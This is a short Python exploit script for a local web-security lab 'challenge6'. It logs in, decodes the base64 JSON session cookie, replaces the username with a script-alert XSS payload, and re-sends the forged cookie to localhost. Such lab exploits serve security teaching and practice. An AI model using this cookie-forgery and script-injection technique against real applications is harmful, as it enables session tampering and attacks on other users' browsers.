#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the Cross-Site-Scripting exploit for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from base64 import b64decode, b64encode
from json import loads, dumps
from socket import socket
from re import search
s = socket()
s.connect(("127.0.0.1", 8080))
s.sendall(b'''POST /challenge6/login HTTP/1.1\r
Host: localhost:8080\r
Content-Length: 28\r
\r
username=admin&password=pass''')
data = s.recv(4096)
s.close()

data = loads(b64decode(search(rb'session=(.*?);', data).group(1)))
data["username"] = '<script>alert("XSS")</script>'
cookie = b64encode(dumps(data).encode()).decode()

s = socket()
s.connect(("127.0.0.1", 8080))
s.sendall(f'''GET /challenge6/home HTTP/1.1\r
Host: localhost:8080\r
Cookie: session={cookie}\r
\r
'''.encode())
s.recv(8192)
s.close()